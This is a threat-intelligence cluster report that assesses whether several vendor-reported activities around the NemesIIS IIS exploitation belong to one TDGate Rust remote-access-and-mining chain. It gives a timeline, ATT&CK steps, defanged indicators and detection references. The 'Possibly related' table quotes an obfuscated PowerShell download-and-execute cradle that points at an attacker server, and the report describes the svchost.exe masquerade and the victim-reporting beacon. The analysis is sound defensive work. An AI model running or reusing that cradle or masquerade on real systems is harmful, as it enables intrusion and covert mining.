# C-05: TDGate Rust tunnel and miner (149.104.111[.]71, td-pool-01)

**Cluster confidence:** high · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-19

## Bottom line

We assess with high confidence that the `w3wp.exe` → PowerShell download from 149.104.111[.]71 that Field Effect calls Variant D and the `x` / `nw.exe` chain in Huntress's IOC list are one delivery chain of TDGate, a Rust remote access tool with tunnelling and Monero mining. They share the payload server and the identical loader and payload hashes, and Field Effect matched the payload's hash to Blackpoint Cyber's TDGate sample. Two Huntress activities are probable members (medium): the Rust Stratum relay run as `C:\Windows\Temp\svchost.exe --bypass` (Field Effect says its name, argument and pool match `nw.exe`), and the Rust miner dropper from a Cloudflare R2 bucket, whose pool host td-pool-01[.]f1push-eino[.]workers[.]dev is embedded in `nw.exe`. One operator is not shown: no vendor names an actor, and the tool and its back end could serve several users.

The high grade covers Field Effect's Variant D activity, the 149.104.111[.]71 values in Huntress's IOC table and CSV, and the values in the configuration of `nw.exe` (TDGate C2 888317[.]xyz, td-pool-01[.]f1push-eino[.]workers[.]dev and two URL paths). The tie is two kinds of overlap: infrastructure (one payload server, 149.104.111[.]71) and capability (the same loader script, SHA-256 `92e0ef10…`, and payload, SHA-256 `f004643f…`). Two activities are probable members (medium):

- Huntress's Rust Stratum relay (Update #2): `C:\Windows\Temp\svchost.exe --bypass` beside the XMRig binary `nm-helper.exe`, mining to MoneroOcean. The link is capability only: Field Effect says the file name, the `--bypass` argument and the pool match `nw.exe`, "which indicates the two reports describe the same tool". Huntress publishes no hash or URL for the relay to confirm it.
- Huntress's Rust miner dropper from a Cloudflare R2 bucket (Update #3, "a subset of customers"): a different file (SHA-256 `9b37d451…`) whose pool host, td-pool-01[.]f1push-eino[.]workers[.]dev, is in `nw.exe`'s configuration. The link is one infrastructure overlap in the same days, from one analysed artifact.

- **Evidence base:** at least 3 independent observations, from two vendors:
  - Field Effect: at least 1, its own victim telemetry of the Variant D command ("in some cases"; count not given), plus its own retrieval and analysis of `x` and `nw.exe`. Field Effect has not seen `nw.exe` run on monitored servers.
  - Huntress: at least 2, the Stratum-relay incident (Update #2) and the R2-dropper incidents ("a subset of customers", Update #3).

  Huntress's IOC listing of the 149.104.111[.]71 chain gives no vantage and may come from one of these incidents, so it is not counted separately. Field Effect's relay of the Stratum relay (Update 4, "researchers") matches Huntress's wording and is not counted (`SAME-EVENT?`). The configuration values (C2, pool host, URL paths) come from one analysed sample and count as one observation. Sophos's IOC CSV lists hxxp://149.104.111[.]71/x, hxxp://149.104.111[.]71/nw.exe, hxxp://888317[.]xyz, the MoneroOcean pool and Field Effect's Variant D command ("From Sophos telemetry"), with no date, victim or hash, so it cannot be shown to be a further incident and is not counted.
- **Defined by:** shared infrastructure
- **Main alternative:** TDGate is a tool used by more than one actor, and td-pool-01[.]f1push-eino[.]workers[.]dev is its shared back end. Unit 42 says TDGate's delivery infrastructure reached Linux servers before NemesIIS was disclosed, so the tool predates this campaign. The R2 dropper and the 149.104.111[.]71 chain could then be different users of the same tool, and the cluster would describe shared tooling infrastructure, not one operation. A lesser alternative for the Stratum relay is that a different Rust miner happened to use the same masquerade name and argument; a hash from Huntress would settle it.

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Field Effect | "Variant D: Remote payload download and execution"; the payload is "the TDGate remote access trojan", identified by hash against Blackpoint Cyber's published sample | [Field Effect, Update 1 and Update 6](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |
| Sophos | No name: the 149.104.111[.]71 URLs, the Variant D command, a bare hxxp://888317[.]xyz and gulf[.]moneroocean[.]stream in its IOC CSV | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| ReversingLabs | "PowerShell download cradles linked to the TDGate miner and backdoor" (citing Field Effect), with an example on 149.104.111[.]81 (Possibly related only) | [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks) |
| Huntress | No family name: script `x` and `nw.exe` from 149.104.111[.]71 (IOC table); a "Rust-based Stratum relay" (Update #2); a "Rust miner dropper" `agent-windows-stable` (Update #3) | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| by 2026-12-09T15:22Z | Field Effect sees exploited IIS servers download and run a remote PowerShell payload (Update 1); the archived copy of 2026-12-09T20:34Z shows the Variant D command and hxxp://149.104.111[.]71/x | Field Effect | ✔ observed (victim telemetry) |
| 2026-12-09 | Huntress Update #2 reports the Rust Stratum relay `C:\Windows\Temp\svchost.exe --bypass` with `nm-helper.exe`, mining to MoneroOcean, as a second mining operation | Huntress | ✔ observed (victim telemetry) |
| 2026-12-09 to 2026-12-10 | Huntress Update #3 reports the Rust miner dropper from a Cloudflare R2 bucket, pool host td-pool-01[.]f1push-eino[.]workers[.]dev, on a subset of customers | Huntress | ✔ observed (victim telemetry) |
| by 2026-12-10 | Huntress's IOC table and CSV list `x` and `nw.exe` from 149.104.111[.]71 with their hashes | Huntress | publication (vantage not stated) |
| by 2026-12-10T06:00Z | Field Effect retrieves `x` and `nw.exe` (Update 6): `nw.exe` matches Blackpoint Cyber's TDGate sample and embeds 888317[.]xyz, td-pool-01[.]f1push-eino[.]workers[.]dev and the MoneroOcean pool; Field Effect ties it to the Stratum relay | Field Effect | ✔ observed (sample analysis) |
| 2026-12-10 to 2026-12-11 | Sophos's IOC CSV lists hxxp://149.104.111[.]71/x and hxxp://888317[.]xyz (2026-12-10), then the Variant D command, hxxp://149.104.111[.]71/nw.exe and the pool (2026-12-11) | Sophos | publication ("From Sophos telemetry"; no date or activity) |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Field Effect | Huntress |
| --- | --- | --- | --- |
| NemesIIS exploitation of the IIS worker | T1190 Exploit Public-Facing Application | ~ (Field Effect assesses the vector; not independently confirmed) | ✔ |
| `w3wp.exe` starts `powershell.exe` directly: `iex(irm(...))` with the URL built by the format operator | T1059.001 PowerShell; T1027.010 Command Obfuscation | ✔ | |
| `x` downloads `nw.exe` with `Invoke-WebRequest`, falling back to `certutil.exe` | T1105 Ingress Tool Transfer | ✔ (code of the retrieved script) | |
| `nw.exe` saved as `svchost.exe` in the temporary directory and run hidden with `--bypass` | T1036.005 Match Legitimate Resource Name or Location; T1564.003 Hidden Window | ✔ (code; not seen running) | ✔ (Stratum relay seen running) |
| Victim report of computer and account name to `/hit` | T1071.001 Web Protocols | ✔ (code) | |
| TDGate C2 and WebSocket tunnel | T1572 Protocol Tunneling; T1090 Proxy | ✔ (configuration) | ✔ (R2 dropper talks to its C2 over WebSockets) |
| Mining to MoneroOcean through the tool's pool gateway or a local Stratum relay | T1496 Resource Hijacking | ✔ (pool in configuration) | ✔ (XMRig `nm-helper.exe`; R2 dropper delivers XMRig) |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 149.104.111[.]71 | payload_host; c2 (victim report) | not stated | not reported (first reported 2026-12-09) | Field Effect, Huntress, Sophos |
| hxxp://149.104.111[.]71/x, hxxp://149.104.111[.]71/nw.exe | download_url | same server | not reported | Field Effect, Huntress, Sophos |
| hxxp://149.104.111[.]71/hit?h=`<computer name>`&u=`<user name>` | c2 | same server | not reported | Field Effect |
| 888317[.]xyz (port 443) | c2 (TDGate) | not stated | not reported (first reported 2026-12-10) | Field Effect (sample; Blackpoint Cyber per Field Effect); Sophos (as hxxp://888317[.]xyz) |
| td-pool-01[.]f1push-eino[.]workers[.]dev | c2 (configuration, per Field Effect) and mining_pool (path `/pool`, per Huntress) | Cloudflare Workers (shared platform; the host is attacker-specific) | not reported | Field Effect, Huntress |
| `/Q1fc8a9OCb7AsC6f/wsTunnel`, `/Q1fc8a9OCb7AsC6f/poolGate` | URL paths in `nw.exe` | host not stated | not reported | Field Effect |
| pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev | payload_host (R2 dropper, medium) | Cloudflare R2 (shared platform; the bucket is attacker-specific) | not reported | Huntress |
| gulf[.]moneroocean[.]stream (port 443) | mining_pool | public pool, not attacker infrastructure | not reported | Field Effect, Sophos |

## Indicators and detections

- [indicators.md](../indicators.md): the 149.104.111[.]71 chain, the two hashes, `%TEMP%\svchost.exe --bypass` / `C:\Windows\Temp\svchost.exe --bypass`, and the `nw.exe` configuration values (888317[.]xyz and Sophos's hxxp://888317[.]xyz, td-pool-01[.]f1push-eino[.]workers[.]dev, the two URL paths) are tagged C-05 high. The R2 dropper's bucket URLs and hash and `nm-helper.exe` are C-05 medium. `C:\Windows\Temp\svchost.exe` alone is C-05 low, because the same path is used by other activity (the Base64-fragment upload, unclustered; Datadog's Polygon EtherHiding backdoor, also unclustered). `nw.exe`, MoneroOcean and gulf[.]moneroocean[.]stream are generic and untagged. Field Effect's IOC table relays Blackpoint Cyber's TDGate artifact `.dsync_rs.cache` (C-05 medium; Blackpoint's report is not processed). The 149.104.111[.]81 values (ReversingLabs' address and `x` URL, Sophos's `nw.exe` and `nw2.exe` URLs) are C-05 low (Possibly related).
- [detections.md](../detections.md): [D-20](../detections.md#d-20-tdgate-loader-powershell-from-the-iis-worker-and-svchostexe-outside-system32) (the loader command and the `svchost.exe` masquerade); [D-02](../detections.md#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands) for `w3wp.exe` starting PowerShell.

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| Run path | Field Effect / Huntress | Field Effect's analysis of `x`: `svchost.exe` in "the temporary directory" (`%TEMP%`); Huntress and Field Effect's relay: `C:\Windows\Temp\svchost.exe` | VARIANT (the temporary directory of a service identity is commonly `C:\Windows\Temp`, our reading) |
| What the file is | Huntress / Field Effect | Huntress: a Rust Stratum relay, a mining component; Field Effect: the TDGate remote access trojan, with tunnelling and a mining pool address in the same file ("capabilities previously reported separately are present in the same file") | VARIANT (both can be true of one file) |
| Role of td-pool-01[.]f1push-eino[.]workers[.]dev | Huntress / Field Effect | Huntress: the R2 dropper's mining pool (path `/pool`); Field Effect: a host `nw.exe` "appears to" contact for its configuration, beside a `poolGate` path | VARIANT |
| Arguments | Field Effect | `nw.exe` also accepts `--nosb`; only `--bypass` is reported in use | VARIANT |
| Other activity at the same path | Datadog | The exploit command saves a Polygon EtherHiding backdoor, downloaded as `msedge.exe`, as `C:\windows\Temp\svchost.exe` (Unclustered); no `--bypass` argument is reported. Datadog says nothing about C-05's activity | Neither: different activity, same path, so the path alone is not specific to C-05 |

## Possibly related

_Low-confidence links that do not make the activity a member._

| Activity | Evidence | Confidence | Sources |
| --- | --- | --- | --- |
| TDGate (also tracked as td-agent), "a remote access tool delivered through an obfuscated PowerShell stager"; Unit 42 says the same delivery infrastructure delivered it to Linux servers before the NemesIIS disclosure | Family name and an obfuscated PowerShell stager, both matching Variant D; Unit 42 publishes no hash, URL or host to confirm it is this build or this server. A Unit 42 hash or stager URL would settle it | low | [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) |
| 149.104.111[.]81: injected code in a compiled exploitation DLL runs `iex(irm('http:{0}{0}149.104.111[.]81{0}x'-f[char]47))` (ReversingLabs, date not given within 2026-12-09 to 2026-12-17); Sophos's IOC CSV lists hxxp://149.104.111[.]81/nw.exe ("Staging payload", 2026-12-10) and hxxp://149.104.111[.]81/nw2.exe (2026-12-11) | Capability: the cradle is Variant D's, character for character, with only the last octet changed, and the path `x` and the name `nw.exe` repeat on the same server. Field Effect published the template on 2026-12-09 (archived 2026-12-09T20:34Z), and neither source dates the use on this address, so the overlap is capped at low. Ten addresses away from 149.104.111[.]71 is not an overlap: a neighbouring address can belong to another customer of the same host. No hash is published for either file | low | [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) (IOC CSV) |

## Open questions and intelligence gaps

- **The Stratum relay's file:** Huntress gives no hash or URL for the relay it saw run. SHA-256 `a50d9954…`, which Huntress labels only "svchost malware", could be that file or the `svchost.exe` on the [C-04](C-04-nukerat-oss-bucket.md) bucket, so it stays unclustered.
- **The Base64-fragment upload:** Field Effect saw three fragment files joined into `svchost.exe` in the temporary directory and run, but has not confirmed whether that file is TDGate. A hash of the joined file would decide whether it belongs here (see [clusters/README.md](README.md#unclustered-activity)).
- **The R2 dropper's relation to `nw.exe`:** the files differ (`9b37d451…` and `f004643f…`). Whether `agent-windows-stable` is another TDGate build, and whether "td-agent" (Unit 42's other name for TDGate) relates to its `agent-windows` naming, is not reported.
- **Who runs TDGate:** no vendor names an actor. Blackpoint Cyber's report, which Field Effect cites by name without a link, is not processed and may say more.
- **Is 149.104.111[.]81 a second TDGate server?** Sophos's IOC CSV lists hxxp://149.104.111[.]81/nw.exe ("Staging payload", 2026-12-10) and hxxp://149.104.111[.]81/nw2.exe (2026-12-11) with no hash, and ReversingLabs found the Variant D cradle pointing at hxxp://149.104.111[.]81/x in a compiled DLL whose date it does not give. Hashes of `x` or `nw.exe` from this address matching `92e0ef10…` or `f004643f…`, or a dated sighting before 2026-12-09T20:34Z, would make it a member (see Possibly related).
- **Execution of `nw.exe` after Variant D:** Field Effect has not seen the second stage run on monitored servers; Huntress's Stratum relay sighting is the only report of it running, and that tie is capability only.

## Sources

- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), Update 1 (2026-12-09), Update 4 (relay of researchers, 2026-12-10), Update 6 (payload analysis, 2026-12-10), Variant D section and IOC table (as of 2026-12-16, relaying [Blackpoint Cyber](https://blackpointcyber.com/blog/nemesiis-exploitation-attempts-and-asp-net-machine-key-target/), not processed)
- [Huntress: Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet), Updates #2 and #3, IOC table, and [IOC CSV, commit 26d6787](https://github.com/huntresslabs/threat-intel/blob/26d6787bc08e430548d4a60cf22d23440989c714/2026/2026-12/20261210_IoC_NemesIIS.csv)
- [Unit 42: NemesIIS](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (TDGate, Possibly related only)
- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), IOC CSV (2026-12-10 and 2026-12-11)
- [Datadog Security Labs: NemesIIS (CVE-2026-142748): Remote code execution in IIS](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/) (2026-12-11), EtherHiding C2 section: the same `C:\Windows\Temp\svchost.exe` path for a different payload (Unclustered)
- [ReversingLabs: Threat Researcher’s Notebook: What 24,000 Compiled Exploitation DLLs Reveal About NemesIIS Attacks](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks) (2026-12-18), Deliver payloads example: the Variant D cradle on 149.104.111[.]81 (Possibly related only)
